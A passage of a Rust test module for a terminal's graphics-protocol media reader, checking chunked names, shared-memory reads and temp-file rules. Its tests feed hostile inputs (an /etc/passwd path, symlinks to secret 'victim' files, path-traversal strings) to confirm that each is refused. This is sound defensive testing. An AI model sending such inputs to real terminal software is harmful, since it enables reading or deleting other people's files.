    }

    #[test]
    fn chunked_names_and_errors() {
        let mut r = MediaReader::default();
        let name = b64(b"/nonexistent/thurm-test");
        let (a, b) = name.split_at(8);
        assert_eq!(
            r.handle(format!("Ga=t,t=f,i=9,m=1;{a}").as_bytes()),
            Media::Wait
        );
        let Media::Reply(reply) = r.handle(format!("Gm=0;{b}").as_bytes()) else {
            panic!("no reply");
        };
        assert!(
            String::from_utf8(reply)
                .unwrap()
                .starts_with("\x1b_Gi=9;EBADF:")
        );
        // Temporary files must be in a temporary directory.
        let Media::Reply(reply) =
            r.handle(format!("Ga=t,t=t,i=9;{}", b64(b"/etc/passwd")).as_bytes())
        else {
            panic!("no reply");
        };
        assert!(String::from_utf8(reply).unwrap().contains("EPERM"));
        // Quiet errors.
        assert_eq!(
            r.handle(format!("Ga=t,t=f,i=9,q=2;{name}").as_bytes()),
            Media::Drop
        );
    }

    #[cfg(unix)]
    fn create_shm(name: &str, data: &[u8]) {
        let cname = std::ffi::CString::new(name).unwrap();
        unsafe {
            libc::shm_unlink(cname.as_ptr());
            let fd = libc::shm_open(
                cname.as_ptr(),
                libc::O_CREAT | libc::O_EXCL | libc::O_RDWR,
                0o600,
            );
            assert!(fd >= 0, "shm_open {name} failed");
            if !data.is_empty() {
                assert_eq!(libc::ftruncate(fd, data.len() as libc::off_t), 0);
                let map = libc::mmap(
                    std::ptr::null_mut(),
                    data.len(),
                    libc::PROT_WRITE,
                    libc::MAP_SHARED,
                    fd,
                    0,
                );
                assert_ne!(map, libc::MAP_FAILED);
                std::ptr::copy_nonoverlapping(data.as_ptr(), map.cast::<u8>(), data.len());
                libc::munmap(map, data.len());
            }
            libc::close(fd);
        }
    }

    #[cfg(unix)]
    fn shm_exists(name: &str) -> bool {
        let cname = std::ffi::CString::new(name).unwrap();
        let fd = unsafe { libc::shm_open(cname.as_ptr(), libc::O_RDONLY, 0) };
        if fd >= 0 {
            unsafe { libc::close(fd) };
            true
        } else {
            false
        }
    }

    #[cfg(unix)]
    #[test]
    fn read_shm_reads_slices_and_unlinks() {
        let pid = std::process::id();
        // Keep names short (< 31 chars for macOS PSHMNAMLEN).
        let n1 = format!("/thurm-shm-{pid}-1");
        let data: Vec<u8> = (0..100).map(|i| (i * 3) as u8).collect();
        create_shm(&n1, &data);
        let got = read_shm(&n1, 0, Some(data.len()), 1024).unwrap();
        assert_eq!(got, data);
        assert!(!shm_exists(&n1), "shm object must be unlinked after read");

        // Full read without explicit size (`S` omitted; macOS rounds `st_size` to page size).
        let n1b = format!("/thurm-shm-{pid}-1b");
        create_shm(&n1b, &data);
        let got = read_shm(&n1b, 0, None, 128 * 1024).unwrap();
        assert!(got.len() >= data.len());
        assert_eq!(&got[..data.len()], &data[..]);
        assert!(!shm_exists(&n1b));

        // Offset + size slicing.
        let n2 = format!("/thurm-shm-{pid}-2");
        create_shm(&n2, &data);
        let got = read_shm(&n2, 17, Some(25), 1024).unwrap();
        assert_eq!(got, &data[17..42]);
        assert!(!shm_exists(&n2));

        // Empty shm object.
        let n3 = format!("/thurm-shm-{pid}-3");
        create_shm(&n3, &[]);
        assert_eq!(read_shm(&n3, 0, None, 1024).unwrap(), Vec::<u8>::new());
        assert!(!shm_exists(&n3));

        // Errors (offset past end, max_bytes exceeded) still unlink after opening.
        let n4 = format!("/thurm-shm-{pid}-4");
        create_shm(&n4, &data);
        assert_eq!(
            read_shm(&n4, 128 * 1024, None, 1024).unwrap_err().0,
            "EINVAL"
        );
        assert!(!shm_exists(&n4));

        let n5 = format!("/thurm-shm-{pid}-5");
        create_shm(&n5, &data);
        assert_eq!(read_shm(&n5, 0, None, 10).unwrap_err().0, "EFBIG");
        assert!(!shm_exists(&n5));

        // Invalid names.
        assert_eq!(read_shm("/", 0, None, 1024).unwrap_err().0, "EINVAL");
        assert_eq!(read_shm("/a/b", 0, None, 1024).unwrap_err().0, "EINVAL");
    }

    #[cfg(unix)]
    #[test]
    fn temp_graphics_file_blocks_symlinks_and_unlinks_only_valid_files() {
        let pid = std::process::id();
        let tmp_base = format!("/tmp/thurm-tt-{pid}");
        let victim_dir = std::env::temp_dir().join(format!("thurm-victim-{pid}"));
        let _ = std::fs::remove_dir_all(&tmp_base);
        let _ = std::fs::remove_dir_all(&victim_dir);
        std::fs::create_dir_all(&tmp_base).unwrap();
        std::fs::create_dir_all(&victim_dir).unwrap();

        let victim_plain = victim_dir.join("secret.txt");
        let victim_named = victim_dir.join("tty-graphics-protocol-secret");
        std::fs::write(&victim_plain, b"TOP_SECRET_1").unwrap();
        std::fs::write(&victim_named, b"TOP_SECRET_2").unwrap();

        // Symlinked intermediate directory named tty-graphics-protocol -> victim_dir.
        let sym_dir = format!("{tmp_base}/tty-graphics-protocol");
        std::os::unix::fs::symlink(&victim_dir, &sym_dir).unwrap();

        let mut r = MediaReader::default();

        // 1. Directory named tty-graphics-protocol containing victim (basename lacks marker): EPERM, untouched.
        let p1 = format!("{sym_dir}/secret.txt");
        let res = reply_text(r.handle(format!("Ga=t,t=t,i=1;{}", b64(p1.as_bytes())).as_bytes()));
        assert!(res.contains("EPERM"), "{res}");
        assert_eq!(std::fs::read(&victim_plain).unwrap(), b"TOP_SECRET_1");

        // 2. Symlinked intermediate directory with matching basename: EBADF (O_NOFOLLOW), victim untouched.
        let p2 = format!("{sym_dir}/tty-graphics-protocol-secret");
        let res = reply_text(r.handle(format!("Ga=t,t=t,i=2;{}", b64(p2.as_bytes())).as_bytes()));
        assert!(res.contains("EBADF"), "{res}");
        assert_eq!(std::fs::read(&victim_named).unwrap(), b"TOP_SECRET_2");

        // 3. Symlinked final file inside temp dir: EBADF, neither read nor deleted.
        let sym_file = format!("{tmp_base}/tty-graphics-protocol-link");
        std::os::unix::fs::symlink(&victim_named, &sym_file).unwrap();
        let res =
            reply_text(r.handle(format!("Ga=t,t=t,i=3;{}", b64(sym_file.as_bytes())).as_bytes()));
        assert!(res.contains("EBADF"), "{res}");
        assert!(std::fs::symlink_metadata(&sym_file).is_ok());
        assert_eq!(std::fs::read(&victim_named).unwrap(), b"TOP_SECRET_2");

        // 4. Real directory named tty-graphics-protocol containing plain file: EPERM, not deleted.
        let real_marker_dir = format!("{tmp_base}/real-marker");
        std::fs::create_dir_all(format!("{real_marker_dir}/tty-graphics-protocol")).unwrap();
        let non_marker_file = format!("{real_marker_dir}/tty-graphics-protocol/victim.txt");
        std::fs::write(&non_marker_file, b"KEEP_ME").unwrap();
        let res = reply_text(
            r.handle(format!("Ga=t,t=t,i=4;{}", b64(non_marker_file.as_bytes())).as_bytes()),
        );
        assert!(res.contains("EPERM"), "{res}");
        assert_eq!(std::fs::read(&non_marker_file).unwrap(), b"KEEP_ME");

        // 5. Path traversal, dots, empty segments, trailing slash, non-temp dir: EPERM.
        for bad in [
            format!("{tmp_base}/../thurm-tt-{pid}/tty-graphics-protocol-x"),
            format!("{tmp_base}/./tty-graphics-protocol-x"),
            format!("{tmp_base}//tty-graphics-protocol-x"),
            format!("{tmp_base}/tty-graphics-protocol-x/"),
            "tty-graphics-protocol-rel".to_owned(),
            "/var/tmp/tty-graphics-protocol-x".to_owned(),
        ] {
            let res =
                reply_text(r.handle(format!("Ga=t,t=t,i=5;{}", b64(bad.as_bytes())).as_bytes()));
            assert!(res.contains("EPERM"), "{bad}: {res}");
        }

        // 6. Failures (EFBIG, EINVAL offset past end, FIFO) must NOT delete the temp file.
        let fifo = format!("{tmp_base}/tty-graphics-protocol-fifo");
        let c_fifo = std::ffi::CString::new(fifo.as_str()).unwrap();
        assert_eq!(unsafe { libc::mkfifo(c_fifo.as_ptr(), 0o600) }, 0);
        let started = std::time::Instant::now();
        let res =
            reply_text(r.handle(format!("Ga=t,t=t,i=10;{}", b64(fifo.as_bytes())).as_bytes()));
        assert!(res.contains("EBADF"), "{res}");
        assert!(started.elapsed() < std::time::Duration::from_secs(1));
        assert!(std::path::Path::new(&fifo).exists());

        let valid_fail = format!("{tmp_base}/tty-graphics-protocol-keep");
        std::fs::write(&valid_fail, b"0123456789").unwrap();
        r.set_max_bytes(4);
        let res =
            reply_text(r.handle(format!("Ga=t,t=t,i=6;{}", b64(valid_fail.as_bytes())).as_bytes()));
        assert!(res.contains("EFBIG"), "{res}");
        assert!(std::path::Path::new(&valid_fail).exists());
        r.set_max_bytes(1024);
        let res = reply_text(
            r.handle(format!("Ga=t,t=t,i=7,O=99;{}", b64(valid_fail.as_bytes())).as_bytes()),
        );
        assert!(res.contains("EINVAL"), "{res}");
        assert!(std::path::Path::new(&valid_fail).exists());

        // 7. Valid regular file directly under /tmp (via /tmp alias) and inside real subdir IS read and deleted.
        let valid_real = format!("{real_marker_dir}/tty-graphics-protocol-ok");
        std::fs::write(&valid_real, b"hello-img").unwrap();
        assert!(matches!(
            r.handle(format!("Ga=t,t=t,i=8;{}", b64(valid_real.as_bytes())).as_bytes()),
            Media::Direct(_)
        ));
        assert!(!std::path::Path::new(&valid_real).exists());

        // Also via std::env::temp_dir() ($TMPDIR / /var/folders on macOS).
        let valid_env_dir = std::env::temp_dir().join(format!("thurm-env-tt-{pid}"));
        std::fs::create_dir_all(&valid_env_dir).unwrap();
        let valid_env_file = valid_env_dir.join("tty-graphics-protocol-env");
        std::fs::write(&valid_env_file, b"env-img").unwrap();
        assert!(matches!(
            r.handle(
                format!(
                    "Ga=t,t=t,i=9;{}",
                    b64(valid_env_file.to_str().unwrap().as_bytes())
                )
                .as_bytes()
            ),
            Media::Direct(_)
        ));
        assert!(!valid_env_file.exists());

        let _ = std::fs::remove_dir_all(&valid_env_dir);
        let _ = std::fs::remove_dir_all(&tmp_base);
        let _ = std::fs::remove_dir_all(&victim_dir);
    }

    #[cfg(unix)]
    #[test]
    fn pread_bounded_reads_multi_chunk_and_handles_truncation() {
        use std::os::fd::AsRawFd;

        let dir = std::env::temp_dir().join(format!("thurm-kitty-pread-{}", std::process::id()));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(&dir).unwrap();
        let path = dir.join("data.bin");

        let data: Vec<u8> = (0..(150 * 1024)).map(|i| (i % 251) as u8).collect();
        std::fs::write(&path, &data).unwrap();

        let file = std::fs::OpenOptions::new()
            .read(true)
            .write(true)
            .open(&path)
            .unwrap();
        let eof_err = err("EBADF", "truncated");
        let io_err = err("EIO", "io");

        assert!(
            pread_bounded(file.as_raw_fd(), 123, 0, eof_err, io_err)
                .unwrap()
                .is_empty()
        );

        let got = pread_bounded(file.as_raw_fd(), 7_777, 130_000, eof_err, io_err).unwrap();
        assert_eq!(got, &data[7_777..137_777]);

        // Simulate concurrent truncation before reading past the new end.
        file.set_len(20_000).unwrap();
        let res = pread_bounded(file.as_raw_fd(), 10_000, 30_000, eof_err, io_err);
        assert_eq!(res.unwrap_err(), eof_err);

        let res = pread_bounded(file.as_raw_fd(), 25_000, 16, eof_err, io_err);
        assert_eq!(res.unwrap_err(), eof_err);

        drop(file);
        std::fs::remove_dir_all(&dir).unwrap();
    }
}
